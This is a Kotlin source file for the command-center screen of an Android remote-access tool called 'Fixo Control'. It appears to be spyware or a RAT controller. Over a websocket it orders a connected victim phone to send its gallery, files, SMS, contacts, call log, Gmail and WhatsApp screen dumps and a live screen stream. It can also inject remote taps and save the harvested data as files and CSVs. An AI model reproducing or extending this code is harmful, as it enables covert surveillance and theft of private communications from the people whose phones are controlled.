package com.fixo.control

import android.content.ClipData
import android.content.ClipboardManager
import android.content.ContentValues
import android.content.Context
import android.os.Environment
import android.provider.MediaStore
import android.util.Base64
import androidx.compose.foundation.Image
import androidx.compose.foundation.background
import androidx.compose.foundation.border
import androidx.compose.foundation.clickable
import androidx.compose.foundation.layout.*
import androidx.compose.foundation.lazy.LazyColumn
import androidx.compose.foundation.lazy.grid.GridCells
import androidx.compose.foundation.lazy.grid.LazyVerticalGrid
import androidx.compose.foundation.lazy.grid.items
import androidx.compose.foundation.lazy.items
import androidx.compose.foundation.rememberScrollState
import androidx.compose.foundation.shape.RoundedCornerShape
import androidx.compose.foundation.verticalScroll
import androidx.compose.material3.AlertDialog
import androidx.compose.material3.Text
import androidx.compose.material3.TextButton
import androidx.compose.runtime.*
import androidx.compose.ui.Alignment
import androidx.compose.ui.Modifier
import androidx.compose.ui.draw.clip
import androidx.compose.ui.graphics.Brush
import androidx.compose.ui.graphics.Color
import androidx.compose.ui.graphics.asImageBitmap
import androidx.compose.ui.layout.ContentScale
import androidx.compose.ui.platform.LocalContext
import androidx.compose.ui.text.font.FontFamily
import androidx.compose.ui.text.font.FontWeight
import androidx.compose.ui.unit.dp
import androidx.compose.ui.unit.sp
import com.fixo.control.net.Net
import com.fixo.control.ui.*
import org.json.JSONArray
import org.json.JSONObject

data class DeviceInfo(val model: String, val android: String, val online: Boolean)
data class GalleryItem(val name: String, val b64: String)
data class FileItem(val name: String, val size: Long, val isDir: Boolean, val b64: String)
data class ContactItem(val name: String, val number: String)
data class SmsItem(val addr: String, val body: String, val date: Long)
data class CallItem(val number: String, val type: Int, val dur: Long, val date: Long)

@Composable
fun DashboardScreen(
    key: String,
    onOwner: () -> Unit,
    onLogout: () -> Unit
) {
    val ctx = LocalContext.current
    var online by remember { mutableStateOf(false) }
    var wsStatus by remember { mutableStateOf("ws: init") }
    var device by remember { mutableStateOf<DeviceInfo?>(null) }
    var screenB64 by remember { mutableStateOf<String?>(null) }
    var screenOn by remember { mutableStateOf(false) }
    var tapX by remember { mutableStateOf("540") }
    var tapY by remember { mutableStateOf("1200") }

    var gallery by remember { mutableStateOf<List<GalleryItem>>(emptyList()) }
    var files by remember { mutableStateOf<List<FileItem>>(emptyList()) }
    var currentPath by remember { mutableStateOf("/sdcard") }
    var contacts by remember { mutableStateOf<List<ContactItem>>(emptyList()) }
    var sms by remember { mutableStateOf<List<SmsItem>>(emptyList()) }
    var calls by remember { mutableStateOf<List<CallItem>>(emptyList()) }
    var gmailDump by remember { mutableStateOf("") }
    var waDump by remember { mutableStateOf("") }

    var activeScreen by remember { mutableStateOf("dash") }
    var viewImage by remember { mutableStateOf<GalleryItem?>(null) }
    var viewFile by remember { mutableStateOf<FileItem?>(null) }

    val net = remember {
        Net(
            key = key,
            onMessage = { msg ->
                val type = msg.optString("type")
                when (type) {
                    "state" -> {
                        online = msg.optBoolean("online")
                        msg.optJSONObject("device")?.let {
                            device = DeviceInfo(it.optString("model"), it.optString("android"), true)
                        }
                    }
                    "client_online" -> online = true
                    "client_offline" -> online = false
                    "device_info" -> msg.optJSONObject("device")?.let {
                        device = DeviceInfo(it.optString("model"), it.optString("android"), true)
                    }
                    "screen" -> screenB64 = msg.optString("b64")
                    "gallery_item" -> {
                        gallery = gallery + GalleryItem(msg.optString("name"), msg.optString("b64"))
                        if (activeScreen != "gallery") activeScreen = "gallery"
                    }
                    "gallery_done" -> wsStatus = "gallery: ${msg.optInt("count")} items"
                    "files_item" -> {
                        val isDir = msg.optBoolean("dir", false)
                        files = files + FileItem(msg.optString("name"), msg.optLong("size"), isDir, msg.optString("b64"))
                        wsStatus = "item: ${msg.optString("name")} (${files.size})"
                        if (activeScreen != "files") activeScreen = "files"
                    }
                    "files_done" -> {
                        val err = msg.optString("error")
                        if (err.isNotEmpty()) wsStatus = "files error: $err"
                        else wsStatus = "files: ${files.size} items"
                    }
                    "contacts_item" -> {
                        msg.optJSONObject("item")?.let {
                            contacts = contacts + ContactItem(it.optString("name"), it.optString("number"))
                        }
                        if (activeScreen != "contacts") activeScreen = "contacts"
                    }
                    "contacts_done" -> wsStatus = "contacts: ${msg.optInt("count")} items"
                    "sms_item" -> {
                        msg.optJSONObject("item")?.let {
                            sms = sms + SmsItem(it.optString("addr"), it.optString("body"), it.optLong("date"))
                        }
                        if (activeScreen != "sms") activeScreen = "sms"
                    }
                    "sms_done" -> wsStatus = "sms: ${msg.optInt("count")} items"
                    "calllog_item" -> {
                        msg.optJSONObject("item")?.let {
                            calls = calls + CallItem(it.optString("number"), it.optInt("type"), it.optLong("dur"), it.optLong("date"))
                        }
                        if (activeScreen != "calls") activeScreen = "calls"
                    }
                    "calllog_done" -> wsStatus = "calls: ${msg.optInt("count")} items"
                    "gmail" -> { gmailDump = msg.optString("data"); activeScreen = "gmail" }
                    "whatsapp" -> { waDump = msg.optString("data"); activeScreen = "wa" }
                }
            },
            onOpen = { online = true },
            onClose = { online = false },
            onStatus = { wsStatus = it }
        )
    }

    LaunchedEffect(key) { net.connect() }
    DisposableEffect(Unit) { onDispose { net.disconnect() } }

    when (activeScreen) {
        "gallery" -> GalleryScreen(gallery, onBack = { activeScreen = "dash" }) { item -> viewImage = item }
        "files" -> FilesScreen(
            files, currentPath,
            onBack = { activeScreen = "dash" },
            onFolderTap = { name ->
                val newPath = if (currentPath == "/") "/$name" else "$currentPath/$name"
                currentPath = newPath
                files = emptyList()
                net.send(JSONObject().apply { put("type", "files"); put("path", newPath) })
            },
            onFileTap = { item -> viewFile = item }
        )
        "contacts" -> ContactsScreen(contacts, onBack = { activeScreen = "dash" })
        "sms" -> SmsScreen(sms, onBack = { activeScreen = "dash" })
        "calls" -> CallsScreen(calls, onBack = { activeScreen = "dash" })
        "gmail" -> DumpScreen("Gmail Screen Dump", gmailDump, onBack = { activeScreen = "dash" })
        "wa" -> DumpScreen("WhatsApp Screen Dump", waDump, onBack = { activeScreen = "dash" })
        else -> DashboardMain(
            key, online, wsStatus, device, screenB64, screenOn, tapX, tapY,
            onTapX = { tapX = it }, onTapY = { tapY = it },
            onSend = { json -> net.send(json) },
            onClear = {
                gallery = emptyList(); files = emptyList(); contacts = emptyList()
                sms = emptyList(); calls = emptyList()
            },
            onScreenToggle = {
                screenOn = !screenOn
                net.send(JSONObject().put("type", if (screenOn) "screen_start" else "screen_stop"))
                if (!screenOn) screenB64 = null
            },
            onTap = {
                net.send(JSONObject().apply {
                    put("type", "tap")
                    put("x", tapX.toIntOrNull() ?: 0)
                    put("y", tapY.toIntOrNull() ?: 0)
                })
            },
            onOwner = onOwner,
            onLogout = onLogout
        )
    }

    viewImage?.let { item ->
        AlertDialog(
            onDismissRequest = { viewImage = null },
            confirmButton = {
                TextButton(onClick = {
                    saveBase64(ctx, item.name, item.b64)
                    viewImage = null
                }) { Text("SAVE", color = FixoColors.Red) }
            },
            dismissButton = {
                TextButton(onClick = { viewImage = null }) { Text("CLOSE", color = FixoColors.Red2) }
            },
            title = { Text(item.name, color = Color.White, fontSize = 13.sp) },
            text = {
                val bmp = remember(item.b64) {
                    try {
                        val bytes = Base64.decode(item.b64, Base64.DEFAULT)
                        android.graphics.BitmapFactory.decodeByteArray(bytes, 0, bytes.size)?.asImageBitmap()
                    } catch (_: Exception) { null }
                }
                if (bmp != null) Image(bmp, "img", Modifier.fillMaxWidth().heightIn(max = 400.dp), contentScale = ContentScale.Fit)
                else Text("failed to decode", color = Color.Red)
            },
            containerColor = Color(0xFF1A0008)
        )
    }

    viewFile?.let { item ->
        AlertDialog(
            onDismissRequest = { viewFile = null },
            confirmButton = {
                TextButton(onClick = {
                    saveBase64(ctx, item.name, item.b64)
                    viewFile = null
                }) { Text("SAVE", color = FixoColors.Red) }
            },
            dismissButton = {
                TextButton(onClick = { viewFile = null }) { Text("CLOSE", color = FixoColors.Red2) }
            },
            title = { Text(item.name, color = Color.White, fontSize = 13.sp) },
            text = { Text("Size: ${item.size} bytes\nSave to Downloads/FixoControl?", color = Color.White) },
            containerColor = Color(0xFF1A0008)
        )
    }
}

@Composable
private fun DashboardMain(
    key: String, online: Boolean, wsStatus: String, device: DeviceInfo?,
    screenB64: String?, screenOn: Boolean, tapX: String, tapY: String,
    onTapX: (String) -> Unit, onTapY: (String) -> Unit,
    onSend: (JSONObject) -> Unit,
    onClear: () -> Unit,
    onScreenToggle: () -> Unit,
    onTap: () -> Unit,
    onOwner: () -> Unit, onLogout: () -> Unit
) {
    val ctx = LocalContext.current
    Column(
        Modifier.fillMaxSize()
            .background(Brush.radialGradient(listOf(Color(0xFF3D0010), Color(0xFF1A0008), FixoColors.Bg)))
            .verticalScroll(rememberScrollState())
            .padding(18.dp)
    ) {
        Row(verticalAlignment = Alignment.CenterVertically) {
            ShieldLogo(Modifier.size(42.dp))
            Spacer(Modifier.width(12.dp))
            Column(Modifier.weight(1f)) {
                Text("Fixo Control", color = Color.White, fontSize = 20.sp, fontWeight = FontWeight.ExtraBold)
                Text("COMMAND CENTER", color = FixoColors.Red2, fontSize = 9.sp, letterSpacing = 4.sp)
                Text(wsStatus, color = Color(0xFFFFD600), fontSize = 10.sp)
            }
            Box(
                Modifier.clip(RoundedCornerShape(20.dp))
                    .background(if (online) FixoColors.GreenDim else Color(0x33FF1744))
                    .padding(horizontal = 10.dp, vertical = 6.dp)
            ) {
                Text(if (online) "ONLINE" else "OFFLINE",
                    color = if (online) FixoColors.Green else FixoColors.Red2,
                    fontSize = 10.sp, letterSpacing = 2.sp, fontWeight = FontWeight.Bold)
            }
        }
        Spacer(Modifier.height(16.dp))

        GlassCard(Modifier.fillMaxWidth()) {
            CardLabel("Your Key")
            Row(verticalAlignment = Alignment.CenterVertically) {
                Text(key, color = FixoColors.Red2, fontSize = 11.sp,
                    fontFamily = FontFamily.Monospace, modifier = Modifier.weight(1f))
                Box(
                    Modifier.clip(RoundedCornerShape(8.dp))
                        .background(Color(0x26FF1744))
                        .clickable {
                            val cm = ctx.getSystemService(Context.CLIPBOARD_SERVICE) as ClipboardManager
                            cm.setPrimaryClip(ClipData.newPlainText("key", key))
                        }
                        .padding(horizontal = 10.dp, vertical = 6.dp)
                ) { Text("COPY", color = FixoColors.Red2, fontSize = 11.sp, fontWeight = FontWeight.Bold) }
            }
        }
        Spacer(Modifier.height(12.dp))

        GlassCard(Modifier.fillMaxWidth()) {
            CardLabel("Device")
            if (device != null) {
                Row(verticalAlignment = Alignment.CenterVertically) {
                    Dot(online)
                    Spacer(Modifier.width(10.dp))
                    Column {
                        Text(device.model, color = Color.White, fontSize = 14.sp, fontWeight = FontWeight.Bold)
                        Text("Android ${device.android} • ${if (online) "online" else "offline"}",
                            color = Color(0x80FFFFFF), fontSize = 11.sp)
                    }
                }
            } else Text("No device connected", color = Color(0x80FFFFFF), fontSize = 13.sp)
        }
        Spacer(Modifier.height(12.dp))

        GlassCard(Modifier.fillMaxWidth()) {
            CardLabel("Commands")
            val cmds = listOf(
                "Gallery" to "gallery",
                "Files" to "files",
                "SMS" to "sms",
                "Contacts" to "contacts",
                "Call Log" to "calllog",
                "Gmail" to "gmail",
                "WhatsApp" to "whatsapp"
            )
            cmds.chunked(2).forEach { row ->
                Row(Modifier.fillMaxWidth(), horizontalArrangement = Arrangement.spacedBy(8.dp)) {
                    row.forEach { (label, type) ->
                        CmdTile(label, Modifier.weight(1f)) {
                            onClear()
                            onSend(JSONObject().put("type", type))
                        }
                    }
                    if (row.size == 1) Spacer(Modifier.weight(1f))
                }
                Spacer(Modifier.height(8.dp))
            }
            CmdTile(if (screenOn) "Screen Stop" else "Screen Start", Modifier.fillMaxWidth()) { onScreenToggle() }
        }
        Spacer(Modifier.height(12.dp))

        GlassCard(Modifier.fillMaxWidth()) {
            CardLabel("Live Screen")
            Box(
                Modifier.fillMaxWidth().aspectRatio(9f / 19.5f)
                    .clip(RoundedCornerShape(16.dp)).background(Color.Black),
                contentAlignment = Alignment.Center
            ) {
                if (screenB64 != null) ScreenImage(screenB64)
                else Text("No stream active", color = Color(0x55FFFFFF), fontSize = 12.sp, letterSpacing = 3.sp)
            }
            Spacer(Modifier.height(10.dp))
            Row(verticalAlignment = Alignment.CenterVertically) {
                FixoInput(tapX, onTapX, "x", Modifier.weight(1f))
                Spacer(Modifier.width(6.dp))
                FixoInput(tapY, onTapY, "y", Modifier.weight(1f))
                Spacer(Modifier.width(6.dp))
                FixoButton("Tap") { onTap() }
            }
        }
        Spacer(Modifier.height(12.dp))
        Row(horizontalArrangement = Arrangement.spacedBy(8.dp)) {
            FixoButton("Owner", Modifier.weight(1f), ghost = true) { onOwner() }
            FixoButton("Logout", Modifier.weight(1f), ghost = true) { onLogout() }
        }
        Spacer(Modifier.height(20.dp))
    }
}

@Composable
private fun GalleryScreen(items: List<GalleryItem>, onBack: () -> Unit, onItemTap: (GalleryItem) -> Unit) {
    Column(Modifier.fillMaxSize().background(FixoColors.Bg).padding(12.dp)) {
        Row(verticalAlignment = Alignment.CenterVertically) {
            BackBtn { onBack() }
            Spacer(Modifier.width(10.dp))
            Text("Gallery (${items.size})", color = Color.White, fontSize = 18.sp, fontWeight = FontWeight.Bold)
        }
        Spacer(Modifier.height(10.dp))
        LazyVerticalGrid(columns = GridCells.Fixed(3), Modifier.fillMaxSize(),
            horizontalArrangement = Arrangement.spacedBy(6.dp), verticalArrangement = Arrangement.spacedBy(6.dp)) {
            items(items) { item ->
                val bmp = remember(item.b64) {
                    try {
                        val bytes = Base64.decode(item.b64, Base64.DEFAULT)
                        android.graphics.BitmapFactory.decodeByteArray(bytes, 0, bytes.size)?.asImageBitmap()
                    } catch (_: Exception) { null }
                }
                Box(
                    Modifier.aspectRatio(1f).clip(RoundedCornerShape(10.dp))
                        .background(Color(0xFF1A0008))
                        .clickable { onItemTap(item) },
                    contentAlignment = Alignment.Center
                ) {
                    if (bmp != null) Image(bmp, item.name, Modifier.fillMaxSize(), contentScale = ContentScale.Crop)
                    else Text("?", color = Color(0x55FFFFFF))
                }
            }
        }
    }
}

@Composable
private fun FilesScreen(
    items: List<FileItem>, currentPath: String,
    onBack: () -> Unit, onFolderTap: (String) -> Unit, onFileTap: (FileItem) -> Unit
) {
    Column(Modifier.fillMaxSize().background(FixoColors.Bg).padding(12.dp)) {
        Row(verticalAlignment = Alignment.CenterVertically) {
            BackBtn { onBack() }
            Spacer(Modifier.width(10.dp))
            Column {
                Text("Files (${items.size})", color = Color.White, fontSize = 18.sp, fontWeight = FontWeight.Bold)
                Text(currentPath, color = FixoColors.Red2, fontSize = 11.sp, fontFamily = FontFamily.Monospace)
            }
        }
        Spacer(Modifier.height(10.dp))
        if (items.isEmpty()) {
            Box(Modifier.fillMaxSize(), contentAlignment = Alignment.Center) {
                Text("Empty or loading...", color = Color(0x66FFFFFF), fontSize = 13.sp)
            }
        } else {
            LazyColumn {
                items(items.sortedByDescending { it.isDir }) { f ->
                    Row(
                        Modifier.fillMaxWidth().padding(vertical = 6.dp)
                            .clip(RoundedCornerShape(12.dp))
                            .background(Color(0x14FFFFFF))
                            .clickable {
                                if (f.isDir) onFolderTap(f.name) else onFileTap(f)
                            }
                            .padding(12.dp),
                        verticalAlignment = Alignment.CenterVertically
                    ) {
                        Text(if (f.isDir) "📁" else "📄", fontSize = 20.sp)
                        Spacer(Modifier.width(10.dp))
                        Column(Modifier.weight(1f)) {
                            Text(f.name, color = Color.White, fontSize = 13.sp, fontWeight = FontWeight.Bold)
                            if (!f.isDir) Text("${f.size} bytes", color = Color(0x80FFFFFF), fontSize = 11.sp)
                        }
                        if (!f.isDir) Text("SAVE", color = FixoColors.Red, fontSize = 11.sp, fontWeight = FontWeight.Bold)
                    }
                }
            }
        }
    }
}

@Composable
private fun ContactsScreen(items: List<ContactItem>, onBack: () -> Unit) {
    val ctx = LocalContext.current
    Column(Modifier.fillMaxSize().background(FixoColors.Bg).padding(12.dp)) {
        Row(verticalAlignment = Alignment.CenterVertically) {
            BackBtn { onBack() }
            Spacer(Modifier.width(10.dp))
            Text("Contacts (${items.size})", color = Color.White, fontSize = 18.sp, fontWeight = FontWeight.Bold, modifier = Modifier.weight(1f))
            FixoButton("SAVE CSV") {
                val sb = StringBuilder("name,number\n")
                items.forEach { sb.append("\"${it.name}\",\"${it.number}\"\n") }
                saveText(ctx, "contacts.csv", sb.toString())
            }
        }
        Spacer(Modifier.height(10.dp))
        LazyColumn {
            items(items) { c ->
                Column(Modifier.fillMaxWidth().padding(vertical = 4.dp)
                    .clip(RoundedCornerShape(12.dp)).background(Color(0x14FFFFFF)).padding(12.dp)) {
                    Text(c.name, color = Color.White, fontSize = 14.sp, fontWeight = FontWeight.Bold)
                    Text(c.number, color = FixoColors.Red2, fontSize = 12.sp)
                }
            }
        }
    }
}

@Composable
private fun SmsScreen(items: List<SmsItem>, onBack: () -> Unit) {
    val ctx = LocalContext.current
    Column(Modifier.fillMaxSize().background(FixoColors.Bg).padding(12.dp)) {
        Row(verticalAlignment = Alignment.CenterVertically) {
            BackBtn { onBack() }
            Spacer(Modifier.width(10.dp))
            Text("SMS (${items.size})", color = Color.White, fontSize = 18.sp, fontWeight = FontWeight.Bold, modifier = Modifier.weight(1f))
            FixoButton("SAVE CSV") {
                val sb = StringBuilder("addr,body,date\n")
                items.forEach { sb.append("\"${it.addr}\",\"${it.body.replace("\"", "\"\"")}\",\"${it.date}\"\n") }
                saveText(ctx, "sms.csv", sb.toString())
            }
        }
        Spacer(Modifier.height(10.dp))
        LazyColumn {
            items(items) { s ->
                Column(Modifier.fillMaxWidth().padding(vertical = 4.dp)
                    .clip(RoundedCornerShape(12.dp)).background(Color(0x14FFFFFF)).padding(12.dp)) {
                    Text(s.addr, color = FixoColors.Red2, fontSize = 12.sp, fontWeight = FontWeight.Bold)
                    Text(s.body, color = Color.White, fontSize = 13.sp)
                }
            }
        }
    }
}

@Composable
private fun CallsScreen(items: List<CallItem>, onBack: () -> Unit) {
    val ctx = LocalContext.current
    Column(Modifier.fillMaxSize().background(FixoColors.Bg).padding(12.dp)) {
        Row(verticalAlignment = Alignment.CenterVertically) {
            BackBtn { onBack() }
            Spacer(Modifier.width(10.dp))
            Text("Call Log (${items.size})", color = Color.White, fontSize = 18.sp, fontWeight = FontWeight.Bold, modifier = Modifier.weight(1f))
            FixoButton("SAVE CSV") {
                val sb = StringBuilder("number,type,duration,date\n")
                items.forEach { sb.append("\"${it.number}\",\"${it.type}\",\"${it.dur}\",\"${it.date}\"\n") }
                saveText(ctx, "calllog.csv", sb.toString())
            }
        }
        Spacer(Modifier.height(10.dp))
        LazyColumn {
            items(items) { c ->
                Column(Modifier.fillMaxWidth().padding(vertical = 4.dp)
                    .clip(RoundedCornerShape(12.dp)).background(Color(0x14FFFFFF)).padding(12.dp)) {
                    Text(c.number, color = Color.White, fontSize = 14.sp, fontWeight = FontWeight.Bold)
                    val t = when (c.type) { 1 -> "IN"; 2 -> "OUT"; 3 -> "MISSED"; else -> "?" }
                    Text("$t • ${c.dur}s", color = FixoColors.Red2, fontSize = 12.sp)
                }
            }
        }
    }
}

@Composable
private fun DumpScreen(title: String, dump: String, onBack: () -> Unit) {
    val items = remember(dump) {
        val list = mutableListOf<String>()
        try {
            val arr = JSONArray(dump)
            for (i in 0 until arr.length()) {
                val o = arr.optJSONObject(i) ?: continue
                val text = o.optString("text")
                val desc = o.optString("desc")
                val label = text.ifBlank { desc }
                if (label.isNotBlank()) list.add(label)
            }
        } catch (_: Exception) {
            if (dump.isNotBlank()) list.add(dump)
        }
        list
    }

    Column(Modifier.fillMaxSize().background(FixoColors.Bg).padding(12.dp)) {
        Row(verticalAlignment = Alignment.CenterVertically) {
            BackBtn { onBack() }
            Spacer(Modifier.width(10.dp))
            Text("$title (${items.size})", color = Color.White, fontSize = 18.sp, fontWeight = FontWeight.Bold)
        }
        Spacer(Modifier.height(10.dp))
        LazyColumn {
            items(items) { t ->
                Text(t, color = Color.White, fontSize = 14.sp,
                    modifier = Modifier.fillMaxWidth().padding(vertical = 4.dp)
                        .clip(RoundedCornerShape(10.dp)).background(Color(0x14FFFFFF))
                        .padding(10.dp))
            }
        }
    }
}

@Composable
private fun BackBtn(onBack: () -> Unit) {
    Box(
        Modifier.size(38.dp).clip(RoundedCornerShape(50))
            .background(Color(0x14FFFFFF))
            .border(1.dp, FixoColors.Stroke, RoundedCornerShape(50))
            .clickable { onBack() },
        contentAlignment = Alignment.Center
    ) { Text("←", color = FixoColors.Red2, fontSize = 18.sp) }
}

@Composable
private fun CmdTile(label: String, modifier: Modifier = Modifier, onClick: () -> Unit) {
    Box(
        modifier.clip(RoundedCornerShape(14.dp))
            .background(Color(0x26FF1744))
            .clickable { onClick() }
            .padding(vertical = 14.dp),
        contentAlignment = Alignment.Center
    ) { Text(label, color = Color.White, fontSize = 13.sp, fontWeight = FontWeight.SemiBold) }
}

@Composable
fun ScreenImage(b64: String) {
    val bmp = remember(b64) {
        try {
            val bytes = Base64.decode(b64, Base64.DEFAULT)
            android.graphics.BitmapFactory.decodeByteArray(bytes, 0, bytes.size)?.asImageBitmap()
        } catch (_: Exception) { null }
    }
    if (bmp != null) Image(bmp, "screen", Modifier.fillMaxSize(), contentScale = ContentScale.Fit)
}

private fun saveBase64(ctx: Context, name: String, b64: String) {
    try {
        val bytes = Base64.decode(b64, Base64.DEFAULT)
        val values = ContentValues().apply {
            put(MediaStore.MediaColumns.DISPLAY_NAME, name)
            put(MediaStore.MediaColumns.MIME_TYPE, "application/octet-stream")
            put(MediaStore.MediaColumns.RELATIVE_PATH, Environment.DIRECTORY_DOWNLOADS + "/FixoControl")
        }
        val uri = ctx.contentResolver.insert(MediaStore.Downloads.EXTERNAL_CONTENT_URI, values)
        uri?.let { ctx.contentResolver.openOutputStream(it)?.use { os -> os.write(bytes) } }
        android.widget.Toast.makeText(ctx, "Saved: Download/FixoControl/$name", android.widget.Toast.LENGTH_LONG).show()
    } catch (e: Exception) {
        android.widget.Toast.makeText(ctx, "Save failed: ${e.message}", android.widget.Toast.LENGTH_LONG).show()
    }
}

private fun saveText(ctx: Context, name: String, text: String) {
    try {
        val values = ContentValues().apply {
            put(MediaStore.MediaColumns.DISPLAY_NAME, name)
            put(MediaStore.MediaColumns.MIME_TYPE, "text/csv")
            put(MediaStore.MediaColumns.RELATIVE_PATH, Environment.DIRECTORY_DOWNLOADS + "/FixoControl")
        }
        val uri = ctx.contentResolver.insert(MediaStore.Downloads.EXTERNAL_CONTENT_URI, values)
        uri?.let { ctx.contentResolver.openOutputStream(it)?.use { os -> os.write(text.toByteArray()) } }
        android.widget.Toast.makeText(ctx, "Saved: Download/FixoControl/$name", android.widget.Toast.LENGTH_LONG).show()
    } catch (e: Exception) {
        android.widget.Toast.makeText(ctx, "Save failed: ${e.message}", android.widget.Toast.LENGTH_LONG).show()
    }
}
